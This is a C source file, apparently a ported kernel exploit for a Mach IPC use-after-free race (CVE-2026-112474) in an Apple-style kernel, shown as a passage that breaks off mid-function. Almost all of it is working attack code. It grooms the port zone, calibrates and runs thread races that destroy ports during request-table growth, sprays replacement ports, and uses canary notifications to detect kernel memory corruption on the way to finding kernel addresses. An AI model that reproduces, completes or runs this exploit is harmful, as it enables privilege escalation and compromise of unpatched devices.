/*
 * IPCUAF.c — CVE-2026-112474 port of the AstraSaw v3 fileport race.
 *
 * Kernel UAF: Mach IPC entry lifetime race.  In 27.0.1 the kernel keeps using a
 * stale ipc_entry pointer after the space lock is dropped and re-acquired; the
 * port can be destroyed and its slot reclaimed between the two critical
 * sections.  Fixed in 27.2.1 (ipc_misc.c adds entry != NULL re-validation).
 *
 * Phase map (ported from AstraSaw/ipc_uaf.m):
 *   1. zone grooming (5120 receive ports, slab-aware holes)
 *   2. race calibration (5 variants x 200 iters)
 *   3. UAF trigger loop (best variant, up to 16000 attempts, outer retries)
 *   4. corruption detection on replacement ports
 *   5. characterization + best-effort kaddr discovery
 */
#include <CoreFoundation/CoreFoundation.h>
#include <dlfcn.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <stdbool.h>
#include <pthread.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <mach/mach.h>
#include <mach/thread_policy.h>

#define IPCUF_SPRAY_COUNT        5120
#define IPCUF_SLAB_PORTS         71
#define IPCUF_RACE_ITERATIONS    16000
#define IPCUF_CAL_ITERS          200
#define IPCUF_REPLACE_PORTS      256
#define IPCUF_VARIANTS           5
#define IPCUF_MAX_ACTIVE_RETRIES 20
#define IPCUF_MAX_OUTER_RETRIES  5
#define IPCUF_IP_CONTEXT         0x78

/* mode 5: request-table saturation + grow-window race (R16)
 *
 * 27.2.1 hardens ipc_port_request_cancel with three fail-closed checks
 * (NULL table, autda failure, index out of capacity).  The only
 * lock-dropping grow on the raced paths is the port request-table grow
 * (ip_unlock(port) -> kalloc -> ip_lock -> re-validate), reached from the
 * request-allocation retry loop.  The window needs a SATURATED table:
 * capacity is a power of two (2..256), so N=capacity registrations leave
 * the free list empty and the next registration must grow.
 */
#define IPCUF_REQ_FILL           128   /* registrations to saturate (>= max power-of-2 cap) */
#define IPCUF_REQ_RACE_ITERS     800
#define IPCUF_REQ_CAL_ITERS      60
#define IPCUF_CHASE_SUBSET       16    /* mode 6: replacements chased per attempt */
#define IPCUF_CANARY_RING        8     /* mode 7: persistent op-canary ring */

static int g_reqsat_chase = 0;         /* mode 6: poisoned-slot chase enabled */
static int g_reqsat_ring = 0;          /* mode 7: persistent canary ring */
static int g_reqsat_groom = 0;         /* mode 8: space-grow regime groom */

/* JS-console step machine: the torn-race experiment driven from the
 * console without rebuilds.  rs_setup builds the saturated groom +
 * canaries; rs_step runs n attempts and returns counters; rs_stop tears
 * down.  The op->destroy spin delay (sweep) is runtime-tunable. */
static int g_rs_up = 0;                /* the groom + canaries are built */
static uint32_t g_rs_att = 0;          /* attempts run so far */
static uint32_t g_rs_hits = 0;
static uint32_t g_rs_buildfail = 0;
static uint32_t g_rs_spin = 0;         /* op->destroy spin delay (0..0x7f) */
static uint32_t g_rs_probe_window = 1024;
static int g_probe_window_on = 1;

/* mode 10: the groom entries themselves are the poisoned-cancel detectors.
 * Every groom port carries a NO_SENDERS request (re-armed by the probe);
 * its destruct takes the RECEIVE path which CANCELS - a stale-write
 * corrupted ie_request walks the torn index against the small table and
 * the confused "notify port" (a neighbouring table's send-once) delivers
 * a SEND_ONCE notification to a FOREIGN canary group.  Strict
 * expected/received accounting per group catches it. */
#define IPCUF_CANARY_GROUPS     64
#define IPCUF_PROBE_WINDOW      1024
static mach_port_t g_gc_canary[IPCUF_CANARY_GROUPS];
static uint32_t g_gc_expected[IPCUF_CANARY_GROUPS];
static uint32_t g_gc_received[IPCUF_CANARY_GROUPS];
static uint32_t g_gc_mismatch[IPCUF_CANARY_GROUPS];
static int g_gc_flagged[IPCUF_CANARY_GROUPS];
static uint32_t g_gc_first_att = 0;      /* att of the first mismatch */
static int g_gc_first_delta = 0;         /* recv - exp at the first mismatch */
static int g_gc_first_seen = 0;

/* mode 9: poisoned-cancel probe pool.  Each P_j carries a NO_SENDERS
 * request (registered on its own name) with a dedicated canary C_j; the
 * entry ie_request is re-armed every attempt by a probe re-registration
 * (cancel of the previous index).  If the stale write of a torn attempt
 * corrupts P_j's entry ie_request, the probe's cancel walks the torn
 * index against P_j's small table and the confused "notify port" read
 * lands in groomed neighbouring memory: an extra SEND_ONCE delivery
 * shows up on a neighbour canary. */
#define IPCUF_POISON_POOL       96
static void ipculog(const char *line);
static int canary_drain(mach_port_t port, int max, uint64_t *out_id);
static mach_port_t g_pp_port[IPCUF_POISON_POOL];
static mach_port_t g_pp_canary[IPCUF_POISON_POOL];
static int g_pp_built = 0;

static void poison_pool_teardown(void) {
    for (uint32_t j = 0; j < IPCUF_POISON_POOL; j++) {
        if (g_pp_port[j] != MACH_PORT_NULL)
            mach_port_destroy(mach_task_self(), g_pp_port[j]);
        if (g_pp_canary[j] != MACH_PORT_NULL)
            mach_port_destroy(mach_task_self(), g_pp_canary[j]);
        g_pp_port[j] = g_pp_canary[j] = MACH_PORT_NULL;
    }
    g_pp_built = 0;
}

static bool poison_pool_build(char *msg, size_t msg_sz) {
    poison_pool_teardown();
    uint32_t built = 0;
    for (uint32_t j = 0; j < IPCUF_POISON_POOL; j++) {
        mach_port_t p = MACH_PORT_NULL, c = MACH_PORT_NULL;
        if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &p)
            != KERN_SUCCESS) break;
        if (mach_port_insert_right(mach_task_self(), p, p,
                                   MACH_MSG_TYPE_MAKE_SEND) != KERN_SUCCESS) {
            mach_port_destroy(mach_task_self(), p);
            break;
        }
        if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &c)
            != KERN_SUCCESS) {
            mach_port_destroy(mach_task_self(), p);
            break;
        }
        mach_port_t prev = MACH_PORT_NULL;
        if (mach_port_request_notification(mach_task_self(), p,
                                           MACH_NOTIFY_NO_SENDERS, 0, c,
                                           MACH_MSG_TYPE_MAKE_SEND_ONCE,
                                           &prev) != KERN_SUCCESS) {
            mach_port_destroy(mach_task_self(), p);
            mach_port_destroy(mach_task_self(), c);
            break;
        }
        g_pp_port[j] = p;
        g_pp_canary[j] = c;
        built++;
    }
    g_pp_built = (built == IPCUF_POISON_POOL);
    snprintf(msg, msg_sz, "poison pool: built=%u/%u", built, IPCUF_POISON_POOL);
    ipculog(msg);
    return g_pp_built;
}

static int poison_pool_probe(uint32_t att) {
    char msg[256];
    int anomalies = 0;
    for (uint32_t j = 0; j < IPCUF_POISON_POOL; j++) {
        if (g_pp_port[j] == MACH_PORT_NULL) continue;
        mach_port_t prev = MACH_PORT_NULL;
        (void)mach_port_request_notification(mach_task_self(), g_pp_port[j],
                                             MACH_NOTIFY_NO_SENDERS, 0,
                                             g_pp_canary[j],
                                             MACH_MSG_TYPE_MAKE_SEND_ONCE,
                                             &prev);
        /* the cancelled previous registration comes back as a send-once
         * name of C_j; dropping it fires a SEND_ONCE notification on C_j
         * (one per probe - the baseline).  A poisoned cancel adds a
         * second one, or drops one on a NEIGHBOUR canary. */
        if (prev != MACH_PORT_NULL)
            mach_port_deallocate(mach_task_self(), prev);
    }
    usleep(2000);
    for (uint32_t j = 0; j < IPCUF_POISON_POOL; j++) {
        if (g_pp_canary[j] == MACH_PORT_NULL) continue;
        int n = canary_drain(g_pp_canary[j], 8, NULL);
        if (n > 1) {
            snprintf(msg, sizeof msg,
                     "poison: C[%u] msgs=%d att=%u", j, n, att);
            ipculog(msg);
            anomalies++;
        }
    }
    return anomalies;
}
static mach_port_t g_canary_ring[IPCUF_CANARY_RING];   /* persistent canaries */
static uint32_t g_canary_used[IPCUF_CANARY_RING];      /* attempts that used it */
static uint32_t g_canary_deliv[IPCUF_CANARY_RING];     /* deliveries seen */
static uint32_t g_canary_opok[IPCUF_CANARY_RING];      /* attempts that registered */

typedef void (*ipculog_fn)(const char *line);

static ipculog_fn g_log = NULL;
static char g_logring[64][200];
static volatile int g_logcount = 0;
static volatile int g_loghead = 0;

static void ipculog(const char *line) {
    if (g_log) g_log(line);
    int slot;
    slot = __sync_fetch_and_add(&g_loghead, 1) % 64;
    __sync_fetch_and_add(&g_logcount, 1);
    snprintf(g_logring[slot], sizeof g_logring[0], "%s", line);
}

const char *b27_ipcuf_log(void) {
    static char out[14000];
    int n = g_logcount;
    if (n > 64) n = 64;
    int start = (g_loghead - n + 128) % 64;
    size_t used = 0;
    out[0] = 0;
    for (int i = 0; i < n && used < sizeof out - 4; i++) {
        int idx = (start + i) % 64;
        used += (size_t)snprintf(out + used, sizeof out - used,
                                 "%s\n", g_logring[idx]);
    }
    return out;
}

typedef int (*fileport_makeport_fn)(int, mach_port_t *);
typedef int (*fileport_makefd_fn)(mach_port_t);

static fileport_makeport_fn g_makeport = NULL;
static fileport_makefd_fn g_makefd = NULL;
static int g_devnull_fd = -1;

static void pin_thread_to_cpu(pthread_t thread, int tag) {
    mach_port_t mthread = pthread_mach_thread_np(thread);
    thread_affinity_policy_data_t policy = { .affinity_tag = tag };
    thread_policy_set(mthread, THREAD_AFFINITY_POLICY,
                      (thread_policy_t)&policy, THREAD_AFFINITY_POLICY_COUNT);
}

static inline bool is_kernel_ptr(uint64_t v) {
    return (v & 0xFFFFFFF000000000ULL) == 0xFFFFFFF000000000ULL &&
           v > 0xFFFFFFF007000000ULL && v < 0xFFFFFFFF00000000ULL;
}

/* ---------------- zone grooming ---------------- */

typedef struct {
    mach_port_t ports[IPCUF_SPRAY_COUNT];
    uint32_t count;
} groom_t;

static void groom_fill(groom_t *g) {
    g->count = 0;
    for (uint32_t i = 0; i < IPCUF_SPRAY_COUNT; i++) {
        mach_port_t p = MACH_PORT_NULL;
        if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &p) != KERN_SUCCESS)
            break;
        mach_port_set_context(mach_task_self(), p,
                              (mach_port_context_t)(0x4141414100000000ULL | i));
        g->ports[g->count++] = p;
    }
}

static void groom_poke_holes(groom_t *g) {
    uint32_t free_start = g->count >= IPCUF_SLAB_PORTS ?
                          g->count - IPCUF_SLAB_PORTS : 0;
    for (uint32_t i = free_start; i < g->count; i++) {
        mach_port_destroy(mach_task_self(), g->ports[i]);
        g->ports[i] = MACH_PORT_NULL;
    }
    g->count = free_start;
}

static groom_t g_groom;                /* mode 8: the space-grow regime groom */

static void groom_cleanup(groom_t *g) {
    for (uint32_t i = 0; i < g->count; i++) {
        if (g->ports[i] != MACH_PORT_NULL)
            mach_port_destroy(mach_task_self(), g->ports[i]);
        g->ports[i] = MACH_PORT_NULL;
    }
    g->count = 0;
}

/* ---------------- race context ---------------- */

typedef struct {
    volatile bool go_destroy;
    volatile bool go_operate;
    volatile bool destroy_done;
    volatile bool operate_done;
    volatile bool stop_spray;
    volatile int destroy_kr;
    volatile int operate_kr;
    mach_port_t target;
    mach_port_t notify_port;
    mach_port_t op_port;         /* mode 5: the name the op registers on */
    uint32_t variant;
    mach_port_t replacements[IPCUF_REPLACE_PORTS];
    volatile uint32_t replace_count;
} race_ctx_t;

static void *thread_destroy(void *arg) {
    race_ctx_t *c = (race_ctx_t *)arg;
    while (!c->go_destroy) { __asm__ volatile("yield" ::: "memory"); }
    c->destroy_kr = (int)mach_port_destroy(mach_task_self(), c->target);
    c->destroy_done = true;
    __asm__ volatile("dmb ish" ::: "memory");
    return NULL;
}

static void *thread_spray_replace(void *arg) {
    race_ctx_t *c = (race_ctx_t *)arg;
    while (!c->go_operate && !c->stop_spray) {
        __asm__ volatile("yield" ::: "memory");
    }
    if (c->stop_spray) return NULL;
    uint32_t n = 0;
    while (!c->stop_spray && n < IPCUF_REPLACE_PORTS) {
        mach_port_t p = MACH_PORT_NULL;
        if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &p) == KERN_SUCCESS) {
            mach_port_insert_right(mach_task_self(), p, p, MACH_MSG_TYPE_MAKE_SEND);
            c->replacements[n++] = p;
            __asm__ volatile("dmb ish" ::: "memory");
        }
    }
    c->replace_count = n;
    return NULL;
}

static void *thread_op_notify(void *arg) {
    race_ctx_t *c = (race_ctx_t *)arg;
    while (!c->go_operate) { __asm__ volatile("yield" ::: "memory"); }
    mach_port_t prev = MACH_PORT_NULL;
    c->operate_kr = (int)mach_port_request_notification(
        mach_task_self(), c->target, MACH_NOTIFY_NO_SENDERS, 0,
        c->notify_port, MACH_MSG_TYPE_MAKE_SEND_ONCE, &prev);
    c->operate_done = true;
    return NULL;
}

static void *thread_op_insert(void *arg) {
    race_ctx_t *c = (race_ctx_t *)arg;
    while (!c->go_operate) { __asm__ volatile("yield" ::: "memory"); }
    c->operate_kr = (int)mach_port_insert_right(
        mach_task_self(), c->target, c->notify_port, MACH_MSG_TYPE_COPY_SEND);
    c->operate_done = true;
    return NULL;
}

static void *thread_op_extract(void *arg) {
    race_ctx_t *c = (race_ctx_t *)arg;
    while (!c->go_operate) { __asm__ volatile("yield" ::: "memory"); }
    mach_port_t extracted = MACH_PORT_NULL;
    mach_msg_type_name_t type = 0;
    kern_return_t kr = mach_port_extract_right(
        mach_task_self(), c->target, MACH_MSG_TYPE_MOVE_SEND, &extracted, &type);
    c->operate_kr = (int)kr;
    c->operate_done = true;
    if (kr == KERN_SUCCESS && extracted != MACH_PORT_NULL)
        mach_port_deallocate(mach_task_self(), extracted);
    return NULL;
}

typedef struct {
    mach_msg_header_t header;
    mach_msg_body_t body;
    mach_msg_ool_ports_descriptor_t ports_desc;
} ool_msg_t;

static void *thread_op_ool(void *arg) {
    race_ctx_t *c = (race_ctx_t *)arg;
    while (!c->go_operate) { __asm__ volatile("yield" ::: "memory"); }
    mach_port_t ports[4] = { c->target, c->target, c->target, c->target };
    mach_port_t recv = MACH_PORT_NULL;
    kern_return_t kr = mach_port_allocate(mach_task_self(),
                                          MACH_PORT_RIGHT_RECEIVE, &recv);
    if (kr == KERN_SUCCESS) {
        kr = mach_port_insert_right(mach_task_self(), recv, recv,
                                    MACH_MSG_TYPE_MAKE_SEND);
        if (kr == KERN_SUCCESS) {
            ool_msg_t msg;
            memset(&msg, 0, sizeof msg);
            msg.header.msgh_bits = MACH_MSGH_BITS_COMPLEX |
                                   MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
            msg.header.msgh_size = (mach_msg_size_t)sizeof msg;
            msg.header.msgh_remote_port = recv;
            msg.body.msgh_descriptor_count = 1;
            msg.ports_desc.address = ports;
            msg.ports_desc.count = 4;
            msg.ports_desc.disposition = MACH_MSG_TYPE_COPY_SEND;
            msg.ports_desc.type = MACH_MSG_OOL_PORTS_DESCRIPTOR;
            kr = mach_msg_send(&msg.header);
        }
        mach_port_destroy(mach_task_self(), recv);
    }
    c->operate_kr = (int)kr;
    c->operate_done = true;
    return NULL;
}

static void *thread_op_fileport(void *arg) {
    race_ctx_t *c = (race_ctx_t *)arg;
    while (!c->go_operate) { __asm__ volatile("yield" ::: "memory"); }
    int fd = g_makefd ? g_makefd(c->target) : -1;
    if (fd >= 0) {
        c->operate_kr = (int)KERN_SUCCESS;
        close(fd);
    } else {
        c->operate_kr = (errno == EBADF) ? 0x4 : (int)KERN_FAILURE;
    }
    c->operate_done = true;
    return NULL;
}

/* mode 5 op: the 129th request registration on a saturated table.
 * alloc fails (free list empty) -> request-table grow -> port+space locks
 * dropped inside the grow -> the destroy lands in that window. */
static void *thread_op_reqnotify(void *arg) {
    race_ctx_t *c = (race_ctx_t *)arg;
    while (!c->go_operate) { __asm__ volatile("yield" ::: "memory"); }
    mach_port_t prev = MACH_PORT_NULL;
    c->operate_kr = (int)mach_port_request_notification(
        mach_task_self(), c->op_port, MACH_NOTIFY_NO_SENDERS, 0,
        c->notify_port, MACH_MSG_TYPE_MAKE_SEND_ONCE, &prev);
    c->operate_done = true;
    return NULL;
}

typedef void *(*op_fn_t)(void *);

static op_fn_t variant_fn(uint32_t v) {
    switch (v) {
        case 0: return thread_op_notify;
        case 1: return thread_op_insert;
        case 2: return thread_op_extract;
        case 3: return thread_op_ool;
        case 4: return thread_op_fileport;
        default: return NULL;
    }
}

/* ---------------- mode 5: request-table saturation race ---------------- */

static mach_port_t detect_entry_corruption(mach_port_t *ports, uint32_t count,
                                           char *detail, size_t detail_sz);

typedef struct {
    mach_port_t target;                        /* T: receive port (destroyed) */
    mach_port_t names[IPCUF_REQ_FILL];         /* G_i: names referencing T */
    mach_port_t canaries[IPCUF_REQ_FILL];      /* N_i: per-name notify ports */
    mach_port_t mbx;                           /* mailbox for name creation */
    uint32_t n_names;
} reqsat_t;

static void reqsat_teardown(reqsat_t *r) {
    for (uint32_t i = 0; i < IPCUF_REQ_FILL; i++) {
        if (r->names[i] != MACH_PORT_NULL)
            mach_port_destroy(mach_task_self(), r->names[i]);
        if (r->canaries[i] != MACH_PORT_NULL)
            mach_port_destroy(mach_task_self(), r->canaries[i]);
        r->names[i] = r->canaries[i] = MACH_PORT_NULL;
    }
    if (r->target != MACH_PORT_NULL)
        mach_port_destroy(mach_task_self(), r->target);
    if (r->mbx != MACH_PORT_NULL)
        mach_port_destroy(mach_task_self(), r->mbx);
    r->target = r->mbx = MACH_PORT_NULL;
    r->n_names = 0;
}

/* Build T + IPCUF_REQ_FILL names referencing it, each carrying a
 * NO_SENDERS request.  A name holding a RECEIVE right cannot take a
 * COPY_SEND of another port (KERN_RIGHT_EXISTS), so the names are made
 * the usual way: a mailbox port receives an OOL_PORTS descriptor holding
 * T's send right, and each receive yields one fresh name for it. */
typedef struct {
    mach_msg_header_t h;
    mach_msg_body_t body;
    mach_msg_ool_ports_descriptor_t d;
} ool1_msg_t;

/* one mailbox round-trip: returns a fresh name holding a send right of
 * the same port the source name holds a send right of */
static mach_port_t ool_copy_name(reqsat_t *r, mach_port_t src,
                                 kern_return_t *krf) {
    mach_port_t ti = MACH_PORT_NULL;
    mach_port_t one = src;
    kern_return_t kr;

    ool1_msg_t smsg;
    memset(&smsg, 0, sizeof smsg);
    smsg.h.msgh_bits = MACH_MSGH_BITS_COMPLEX |
                       MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
    smsg.h.msgh_size = (mach_msg_size_t)sizeof smsg;
    smsg.h.msgh_remote_port = r->mbx;
    smsg.h.msgh_id = 0x5151;
    smsg.body.msgh_descriptor_count = 1;
    smsg.d.address = &one;
    smsg.d.count = 1;
    smsg.d.deallocate = FALSE;
    smsg.d.copy = MACH_MSG_PHYSICAL_COPY;
    smsg.d.disposition = MACH_MSG_TYPE_COPY_SEND;
    smsg.d.type = MACH_MSG_OOL_PORTS_DESCRIPTOR;
    kr = mach_msg_send(&smsg.h);
    if (kr != KERN_SUCCESS) {
        if (krf) *krf = 0x10000000 | kr;
        return MACH_PORT_NULL;
    }

    ool1_msg_t rmsg;
    memset(&rmsg, 0, sizeof rmsg);
    char rcvbuf[sizeof(ool1_msg_t) + 0x100];
    memcpy(rcvbuf, &rmsg, sizeof rmsg);
    kr = mach_msg((mach_msg_header_t *)rcvbuf, MACH_RCV_MSG, 0,
                  (mach_msg_size_t)sizeof rcvbuf, r->mbx, 0, MACH_PORT_NULL);
    if (kr != KERN_SUCCESS) { if (krf) *krf = kr; return MACH_PORT_NULL; }
    {
        ool1_msg_t *rr = (ool1_msg_t *)rcvbuf;
        if (rr->d.address)
            ti = ((mach_port_t *)rr->d.address)[0];
        if (rr->d.address)
            vm_deallocate(mach_task_self(),
                          (vm_address_t)rr->d.address,
                          rr->d.count * sizeof(mach_port_t));
    }
    if (krf) *krf = kr;
    return ti;
}

static bool reqsat_build(reqsat_t *r, char *msg, size_t msg_sz) {
    memset(r, 0, sizeof *r);
    kern_return_t kr;
    kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &r->target);
    if (kr != KERN_SUCCESS) return false;
    kr = mach_port_insert_right(mach_task_self(), r->target, r->target,
                                MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) { reqsat_teardown(r); return false; }
    kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &r->mbx);
    if (kr != KERN_SUCCESS) { reqsat_teardown(r); return false; }
    /* the mailbox needs a send right for the self-sends (COPY_SEND remote) */
    kr = mach_port_insert_right(mach_task_self(), r->mbx, r->mbx,
                                MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) { reqsat_teardown(r); return false; }

    uint32_t filled = 0;
    for (uint32_t i = 0; i < IPCUF_REQ_FILL; i++) {
        mach_port_t n = MACH_PORT_NULL, ti = MACH_PORT_NULL;
        if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &n)
            != KERN_SUCCESS) {
            snprintf(msg, msg_sz, "reqsat: alloc-n failed i=%u", i);
            ipculog(msg);
            break;
        }
        ti = ool_copy_name(r, r->target, &kr);
        if (ti == MACH_PORT_NULL) {
            mach_port_destroy(mach_task_self(), n);
            if (kr & 0x10000000) {
                snprintf(msg, msg_sz, "reqsat: name failed i=%u kr=0x%x (recv)",
                         i, kr);
            } else {
                snprintf(msg, msg_sz, "reqsat: name failed i=%u kr=0x%x (send)",
                         i, kr & 0xFFFF);
            }
            ipculog(msg);
            break;
        }
        mach_port_t prev = MACH_PORT_NULL;
        kr = mach_port_request_notification(mach_task_self(), ti,
                                            MACH_NOTIFY_NO_SENDERS, 0, n,
                                            MACH_MSG_TYPE_MAKE_SEND_ONCE, &prev);
        if (kr != KERN_SUCCESS) {
            mach_port_destroy(mach_task_self(), ti);
            mach_port_destroy(mach_task_self(), n);
            snprintf(msg, msg_sz, "reqsat: request failed i=%u kr=0x%x", i, kr);
            ipculog(msg);
            break;
        }
        r->names[filled] = ti;
        r->canaries[filled] = n;
        filled++;
    }
    r->n_names = filled;
    if (filled < IPCUF_REQ_FILL) {
        snprintf(msg, msg_sz, "reqsat: filled=%u/%u", filled, IPCUF_REQ_FILL);
        ipculog(msg);
        reqsat_teardown(r);
        return false;
    }
    return true;
}

/* Drain a canary port non-blockingly; returns the message count. */
static int canary_drain(mach_port_t port, int max, uint64_t *out_id) {
    typedef struct {
        mach_msg_header_t h;
        char body[0x80];
    } notif_buf_t;
    notif_buf_t buf;
    int n = 0;
    while (n < max) {
        memset(&buf, 0, sizeof buf);
        kern_return_t kr = mach_msg(&buf.h, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0,
                                    (mach_msg_size_t)sizeof buf, port, 0,
                                    MACH_PORT_NULL);
        if (kr != KERN_SUCCESS) break;
        if (n == 0 && out_id) *out_id = (uint64_t)buf.h.msgh_id;
        n++;
    }
    return n;
}

/* mode 5 race attempt: build saturated table, race 129th registration vs
 * destroy, then look for cross-delivered notifications (the torn-pair
 * artifact of the unhardened cancel) plus the usual entry corruption. */
static int reqsat_attempt(uint32_t att, uint32_t destroy_mode) {
    (void)destroy_mode;
    char msg[512];
    reqsat_t rs;
    if (!reqsat_build(&rs, msg, sizeof msg)) {
        reqsat_teardown(&rs);
        return -1;
    }

    /* the 129th name the op registers on */
    kern_return_t kr;
    mach_port_t g0 = ool_copy_name(&rs, rs.target, &kr);
    if (g0 == MACH_PORT_NULL) {
        snprintf(msg, sizeof msg, "reqsat: op-name failed kr=0x%x", kr);
        ipculog(msg);
        reqsat_teardown(&rs);
        return -1;
    }
    mach_port_t n_op = MACH_PORT_NULL;
    uint32_t ring_idx = 0;
    if (g_reqsat_ring) {
        ring_idx = att % IPCUF_CANARY_RING;
        n_op = g_canary_ring[ring_idx];
        g_canary_used[ring_idx]++;
    } else {
        if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &n_op)
            != KERN_SUCCESS) {
            mach_port_destroy(mach_task_self(), g0);
            reqsat_teardown(&rs);
            return -1;
        }
    }

    race_ctx_t ctx;
    memset(&ctx, 0, sizeof ctx);
    ctx.target = rs.target;          /* destroyer kills the receive name */
    ctx.notify_port = n_op;          /* op's own canary */
    ctx.op_port = g0;                /* op registers here */
    ctx.variant = 5;

    pthread_t td, to, ts;
    pthread_create(&ts, NULL, thread_spray_replace, &ctx);
    pthread_create(&to, NULL, thread_op_reqnotify, &ctx);
    pthread_create(&td, NULL, thread_destroy, &ctx);
    pin_thread_to_cpu(td, 1);
    pin_thread_to_cpu(to, 1);
    pin_thread_to_cpu(ts, 1);
    usleep(3 + (int)(att & 0x7));
    ctx.go_operate = true;
    __asm__ volatile("dmb ish" ::: "memory");
    /* sweep the op->destroy gap: the grow (alloc+copy) takes a few us;
     * vary the delay so attempts land at different points inside it */
    for (volatile int d = 0; d < (int)(g_rs_spin ? g_rs_spin : (att & 0x7f)); d++) {}
    ctx.go_destroy = true;
    __asm__ volatile("dmb ish" ::: "memory");
    pthread_join(td, NULL);
    pthread_join(to, NULL);
    ctx.stop_spray = true;
    pthread_join(ts, NULL);

    int hits = 0;
    bool op_ok = (ctx.operate_kr == KERN_SUCCESS);

    /* let in-flight deliveries land before the sweep */
    usleep(2000);

    /* each canary must receive EXACTLY one notification (its own request
     * cancel on T's death).  >=2 on one canary, or any message on n_op
     * when the op failed to register, = a confused delivery = hit. */
    uint32_t delivered = 0, multi = 0;
    uint64_t id_op = 0;
    if (ctx.destroy_done) {
        int n_op_cnt;
        if (g_reqsat_ring) {
            /* drain the persistent ring; track counts per canary */
            n_op_cnt = canary_drain(n_op, 8, &id_op);
            g_canary_deliv[ring_idx] += (uint32_t)n_op_cnt;
            if (n_op_cnt > 0 && !op_ok) {
                if ((att % 10) == 0) {
                    snprintf(msg, sizeof msg,
                             "TORN HIT att=%u op_kr=0x%x ring=%u msgs=%d id=%llu",
                             att, ctx.operate_kr, ring_idx, n_op_cnt,
                             (unsigned long long)id_op);
                    ipculog(msg);
                }
                hits = 1;
            }
        } else {
            n_op_cnt = canary_drain(n_op, 8, &id_op);
        }
        delivered += (uint32_t)n_op_cnt;
        if (n_op_cnt > 0 && !op_ok && !g_reqsat_ring) {
            snprintf(msg, sizeof msg,
                     "TORN HIT att=%u op_kr=0x%x op-canary msgs=%d id=%llu",
                     att, ctx.operate_kr, n_op_cnt,
                     (unsigned long long)id_op);
            ipculog(msg);
            hits = 1;
        }
        for (uint32_t i = 0; i < rs.n_names; i++) {
            uint64_t id = 0;
            int n = canary_drain(rs.canaries[i], 8, &id);
            delivered += (uint32_t)n;
            if (n > 1) {
                multi++;
                snprintf(msg, sizeof msg,
                         "canary[%u] multi=%d id0=%llu att=%u",
                         i, n, (unsigned long long)id, att);
                ipculog(msg);
                hits = 1;
            }
        }
    }

    /* replacement-port entry corruption (existing detector) */
    if (ctx.destroy_done && ctx.replace_count > 0) {
        char det[256];
        mach_port_t cp = detect_entry_corruption(
            ctx.replacements, ctx.replace_count, det, sizeof det);
        if (cp != MACH_PORT_NULL) {
            snprintf(msg, sizeof msg,
                     "reqsat UAF cand att=%u op_kr=0x%x %s",
                     att, ctx.operate_kr, det);
            ipculog(msg);
            hits = 2;
            mach_port_destroy(mach_task_self(), cp);
            for (uint32_t j = 0; j < ctx.replace_count; j++)
                if (ctx.replacements[j] == cp)
                    ctx.replacements[j] = MACH_PORT_NULL;
        }
    }

    /* post-mortem on the op's own name: after a torn registration the
     * entry can still carry a request index (dangling state).  A follow-up
     * destroy walks the cancel with that index against memory the kernel
     * may already have freed. */
    if (hits == 1 && ctx.destroy_done && ctx.operate_kr != KERN_SUCCESS) {
        mach_port_type_t pt = 0;
        kern_return_t pkr = mach_port_type(mach_task_self(), g0, &pt);
        if ((att % 10) == 0) {
            snprintf(msg, sizeof msg, "g0 post kr=0x%x pt=0x%x att=%u",
                     pkr, pt, att);
            ipculog(msg);
        }
        if (pkr == KERN_SUCCESS && (pt & MACH_PORT_TYPE_DEAD_NAME)) {
            snprintf(msg, sizeof msg,
                     "g0 torn state att=%u type=DEAD_NAME - followup destroy",
                     att);
            ipculog(msg);
            hits = 3;
        }
    }

    /* mode 6 chase: a torn attempt frees the op name's entry into the space
     * free list; the replacement spray may have grabbed that poisoned slot
     * (with a stale request index).  Give every surviving replacement port
     * a request table through a secondary name (this also grooms the zone
     * with adjacent tables), then destroy the replacements - a poisoned
     * slot walks the torn cancel with an out-of-capacity index, and 27.0.1
     * reads/writes past the table anyway. */
    if (g_reqsat_chase && ctx.replace_count > 0) {
        mach_port_t sname[IPCUF_CHASE_SUBSET];
        mach_port_t scan[IPCUF_CHASE_SUBSET];
        uint32_t nc = ctx.replace_count < IPCUF_CHASE_SUBSET ?
                      ctx.replace_count : IPCUF_CHASE_SUBSET;
        for (uint32_t j = 0; j < nc; j++) {
            sname[j] = scan[j] = MACH_PORT_NULL;
            mach_port_t R = ctx.replacements[j];
            if (R == MACH_PORT_NULL) continue;
            mach_port_t S = ool_copy_name(&rs, R, NULL);
            if (S == MACH_PORT_NULL) continue;
            mach_port_t C = MACH_PORT_NULL;
            if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE,
                                   &C) != KERN_SUCCESS) {
                mach_port_destroy(mach_task_self(), S);
                continue;
            }
            mach_port_t prev = MACH_PORT_NULL;
            if (mach_port_request_notification(mach_task_self(), S,
                                               MACH_NOTIFY_NO_SENDERS, 0, C,
                                               MACH_MSG_TYPE_MAKE_SEND_ONCE,
                                               &prev) != KERN_SUCCESS) {
                mach_port_destroy(mach_task_self(), S);
                mach_port_destroy(mach_task_self(), C);
                continue;
            }
            sname[j] = S;
            scan[j] = C;
        }
        /* probe registration on each replacement: if allocate did NOT
         * clear ie_request on the poisoned slot, request_alloc cancels
         * the stale index against the live table we just built (27.0.1
         * reads/writes past the table) - the confused delivery lands on
         * whatever grooms the neighbouring memory.  The probe itself
         * then registers normally. */
        for (uint32_t j = 0; j < nc; j++) {
            mach_port_t R = ctx.replacements[j];
            mach_port_t prev = MACH_PORT_NULL;
            kern_return_t pkr;
            if (R == MACH_PORT_NULL || scan[j] == MACH_PORT_NULL) continue;
            pkr = mach_port_request_notification(
